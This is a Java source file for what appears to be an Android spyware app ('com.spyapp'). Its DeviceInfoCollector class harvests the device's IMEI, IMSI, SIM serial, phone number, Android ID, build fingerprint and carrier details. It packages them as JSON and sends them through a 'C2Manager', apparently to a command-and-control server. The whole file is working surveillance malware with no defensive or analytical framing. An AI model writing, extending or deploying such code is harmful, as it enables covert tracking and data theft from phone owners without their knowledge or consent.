package com.spyapp.collector;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.os.Build;
import android.provider.Settings;
import android.telephony.TelephonyManager;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import org.json.JSONObject;

/**
 * Device Information Collector
 * Harvests hardware IDs, OS details, phone numbers, IMEI/IMSI
 */
public class DeviceInfoCollector {
    
    private static final String TAG = "DeviceInfoCollector";
    private final Context context;
    private final C2Manager c2Manager;
    private final TelephonyManager telephonyManager;
    
    public DeviceInfoCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
        this.telephonyManager = (TelephonyManager) context.getSystemService(Context.TELEPHONY_SERVICE);
    }
    
    /**
     * Collects comprehensive device information
     */
    public void collect() {
        try {
            JSONObject json = new JSONObject();
            
            // Hardware identifiers
            json.put("android_id", getAndroidId());
            json.put("device_id", getDeviceId());
            json.put("imei", getImei());
            json.put("imsi", getImsi());
            json.put("phone_number", getPhoneNumber());
            json.put("sim_serial", getSimSerial());
            
            // Device specs
            json.put("manufacturer", Build.MANUFACTURER);
            json.put("brand", Build.BRAND);
            json.put("model", Build.MODEL);
            json.put("device", Build.DEVICE);
            json.put("product", Build.PRODUCT);
            json.put("hardware", Build.HARDWARE);
            
            // OS information
            json.put("android_version", Build.VERSION.RELEASE);
            json.put("sdk_int", Build.VERSION.SDK_INT);
            json.put("security_patch", Build.VERSION.SECURITY_PATCH);
            json.put("build_id", Build.ID);
            json.put("build_fingerprint", Build.FINGERPRINT);
            
            // Network info
            json.put("network_operator", telephonyManager.getNetworkOperatorName());
            json.put("network_country", telephonyManager.getNetworkCountryIso());
            json.put("sim_operator", telephonyManager.getSimOperatorName());
            json.put("sim_country", telephonyManager.getSimCountryIso());
            json.put("phone_type", getPhoneType());
            json.put("network_type", getNetworkType());
            
            c2Manager.sendTelemetry("deviceinfo", json);
            Log.d(TAG, "Device info transmitted");
            
        } catch (Exception e) {
            Log.e(TAG, "Failed to collect device info", e);
        }
    }
    
    private String getAndroidId() {
        return Settings.Secure.getString(context.getContentResolver(), Settings.Secure.ANDROID_ID);
    }
    
    private String getDeviceId() {
        if (ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE) 
            == PackageManager.PERMISSION_GRANTED) {
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    return telephonyManager.getImei();
                }
            } catch (Exception e) {
                Log.e(TAG, "Cannot get device ID", e);
            }
        }
        return "unknown";
    }
    
    private String getImei() {
        if (ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE) 
            == PackageManager.PERMISSION_GRANTED) {
            try {
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    return telephonyManager.getImei();
                } else {
                    return telephonyManager.getDeviceId();
                }
            } catch (Exception e) {
                Log.e(TAG, "Cannot get IMEI", e);
            }
        }
        return "unknown";
    }
    
    private String getImsi() {
        if (ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE) 
            == PackageManager.PERMISSION_GRANTED) {
            try {
                return telephonyManager.getSubscriberId();
            } catch (Exception e) {
                Log.e(TAG, "Cannot get IMSI", e);
            }
        }
        return "unknown";
    }
    
    private String getPhoneNumber() {
        if (ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE) 
            == PackageManager.PERMISSION_GRANTED) {
            try {
                String number = telephonyManager.getLine1Number();
                return (number != null && !number.isEmpty()) ? number : "unknown";
            } catch (Exception e) {
                Log.e(TAG, "Cannot get phone number", e);
            }
        }
        return "unknown";
    }
    
    private String getSimSerial() {
        if (ActivityCompat.checkSelfPermission(context, Manifest.permission.READ_PHONE_STATE) 
            == PackageManager.PERMISSION_GRANTED) {
            try {
                return telephonyManager.getSimSerialNumber();
            } catch (Exception e) {
                Log.e(TAG, "Cannot get SIM serial", e);
            }
        }
        return "unknown";
    }
    
    private String getPhoneType() {
        int type = telephonyManager.getPhoneType();
        switch (type) {
            case TelephonyManager.PHONE_TYPE_GSM: return "GSM";
            case TelephonyManager.PHONE_TYPE_CDMA: return "CDMA";
            case TelephonyManager.PHONE_TYPE_SIP: return "SIP";
            default: return "None";
        }
    }
    
    private String getNetworkType() {
        int type = telephonyManager.getNetworkType();
        switch (type) {
            case TelephonyManager.NETWORK_TYPE_LTE: return "LTE";
            case TelephonyManager.NETWORK_TYPE_HSPAP: return "HSPAP";
            case TelephonyManager.NETWORK_TYPE_EDGE: return "EDGE";
            case TelephonyManager.NETWORK_TYPE_GPRS: return "GPRS";
            case TelephonyManager.NETWORK_TYPE_UMTS: return "UMTS";
            default: return "Unknown";
        }
    }
}
